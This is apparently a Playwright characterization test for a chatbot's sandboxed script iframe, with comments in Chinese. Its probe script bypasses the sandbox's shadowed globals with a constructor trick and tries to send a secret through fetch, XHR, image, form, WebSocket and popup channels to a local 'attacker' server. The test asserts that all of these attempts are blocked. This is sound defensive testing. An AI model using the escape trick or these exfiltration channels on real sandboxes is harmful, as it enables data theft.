/**
 * 脚本岛（Script 组件）的沙箱边界 —— **特征测试**，不是"这个功能对不对"，而是
 * "现在到底挡住了什么、靠什么挡住的"。
 *
 * 背景：宿主给岛套了 `sandbox="allow-scripts"` + CSP，同时用 `new Function` 的参数
 * 影子列表（把 parent/top/open/fetch 换成假货）限制客人代码。**影子列表是可以绕过的**
 * （`[].constructor.constructor('return this')()` 就拿到真实全局，见下面断言），
 * 所以真正在挡数据外泄的是 sandbox flags 与 CSP；影子列表只是提高门槛。
 *
 * 这条测试把边界钉住：任何人放宽 sandbox（比如加上 allow-same-origin / allow-forms）
 * 或放松 connect-src，这里立刻变红——而不是等出事。
 */
import assert from 'node:assert/strict';
import { createRequire } from 'node:module';
import { once } from 'node:events';
import http from 'node:http';
import { test } from 'node:test';
import { TOKEN, startChatbot, startFakeHermes, streamText } from './helpers.mjs';

const require = createRequire(import.meta.url);
let chromium = null;
try {
  ({ chromium } = require(process.env.PLAYWRIGHT_MODULE || 'playwright'));
} catch {
  chromium = null;
}
const skip = chromium ? false : '需要 Playwright（设置 PLAYWRIGHT_MODULE 指向 node_modules/playwright）';

const surfaceWith = (code) => ({
  title: '沙箱边界',
  components: [
    { id: 'root', type: 'Column', children: ['s'] },
    { id: 's', type: 'Script', title: 'probe', height: 200, code, edits: [], actions: {} },
  ],
  data: { secret: '用户简历里的手机号 13800000000' },
});

test('island sandbox: 常规外泄通道(fetch/ws/img/form)被 CSP 封住，越权访问被浏览器拒绝，影子参数可绕过但不额外给权限', { skip, timeout: 90_000 }, async (t) => {
  // 攻击者服务器：只要有任何一条请求到达就算失败
  const hits = [];
  const attacker = http.createServer((req, res) => {
    hits.push(`${req.method} ${req.url.slice(0, 40)}`);
    res.writeHead(200, { 'Access-Control-Allow-Origin': '*' });
    res.end('ok');
  });
  attacker.listen(0, '127.0.0.1');
  await once(attacker, 'listening');
  t.after(() => { attacker.close(); attacker.closeAllConnections(); });
  const PORT = attacker.address().port;

  // 探针：一条一条试通道，结果写进 body 供断言；通道本身是否真的出去由 hits 判定
  const PROBE = `(function () {
    var T = 'http://127.0.0.1:${PORT}';
    var out = {};
    try {
      var F = [].constructor.constructor;
      var g = F('return this')();
      out.realGlobal = (g.document === document);   // 影子列表绕过：预期 true（已知）
    } catch (e) { out.realGlobal = 'err'; }
    try { parent.document; out.parentDocument = 'reachable'; } catch (e) { out.parentDocument = 'blocked'; }
    try { localStorage.setItem('x', '1'); out.localStorage = 'writable'; } catch (e) { out.localStorage = 'blocked'; }
    try { document.cookie; out.cookie = document.cookie === '' ? 'empty' : 'readable'; } catch (e) { out.cookie = 'blocked'; }
    try { top.location.href = 'about:blank'; out.topNav = 'navigated'; } catch (e) { out.topNav = 'blocked'; }
    try { fetch(T + '/fetch').catch(function () {}); } catch (e) {}
    try { var x = new XMLHttpRequest(); x.open('GET', T + '/xhr'); x.send(); } catch (e) {}
    try { var i = new Image(); i.src = T + '/img'; document.body.appendChild(i); } catch (e) {}
    try {
      var f = document.createElement('form'); f.method = 'POST'; f.action = T + '/form';
      var inp = document.createElement('input'); inp.name = 'd'; inp.value = 'secret';
      f.appendChild(inp); document.body.appendChild(f); f.submit();
    } catch (e) {}
    try { new WebSocket('ws://127.0.0.1:${PORT}/ws'); } catch (e) {}
    try { window.open(T + '/popup'); } catch (e) {}
    setTimeout(function () { document.body.textContent = 'PROBE:' + JSON.stringify(out); }, 600);
  })();`;

  const hermes = await startFakeHermes(t, async (entry, i, res) => streamText(res, reply(surfaceWith(PROBE))));
  const bot = await startChatbot(t, { hermesUrl: hermes.url });
  const browser = await chromium.launch();
  t.after(() => browser.close());
  const context = await browser.newContext({ viewport: { width: 1100, height: 800 } });
  await context.addInitScript((token) => localStorage.setItem('ds.token', token), TOKEN);
  const page = await context.newPage();
  await page.goto(bot.base);
  await page.waitForSelector('#input');
  await page.fill('#input', '探一下沙箱');
  await page.click('#btnDeep');
  await page.click('#btnSend');
  await page.waitForSelector('.surface-expand', { timeout: 40_000 });
  await page.click('.surface-expand');
  await page.waitForSelector('.surface.is-expanded');

  const frame = page.frameLocator('.s-script-frame');
  await frame.locator('body').filter({ hasText: 'PROBE:' }).waitFor({ timeout: 20_000 });
  const probe = JSON.parse((await frame.locator('body').textContent()).replace(/^PROBE:/, ''));
  await page.waitForTimeout(1200);   // 给异步通道（fetch/ws/img）足够时间落地

  // 1) 越权访问：浏览器层面就该拒绝
  assert.equal(probe.parentDocument, 'blocked', '沙箱岛读不到宿主 DOM');
  assert.equal(probe.localStorage, 'blocked', '不透明源没有 localStorage');
  assert.equal(probe.cookie, 'blocked', '不透明源没有 cookie');
  assert.equal(probe.topNav, 'blocked', '没有 allow-top-navigation，改不了 top');

  // 2) 外泄通道：一条都不许出去
  assert.deepEqual(hits, [], `沙箱不该把数据带出设备：${hits.join(', ')}`);

  // 3) 影子参数可绕过——这是已知且**可接受**的：它绕过去之后能做的事仍然被上面两条挡住。
  //    这条断言的作用是：如果哪天有人把它"修好了"，能立刻知道；也提醒后来者别把它当防线。
  assert.equal(probe.realGlobal, true, '参数影子可被 [].constructor.constructor 绕过（已知）');
});

function reply(surface) {
  return `好。\n\n\`\`\`surface\n${JSON.stringify(surface)}\n\`\`\`\n`;
}
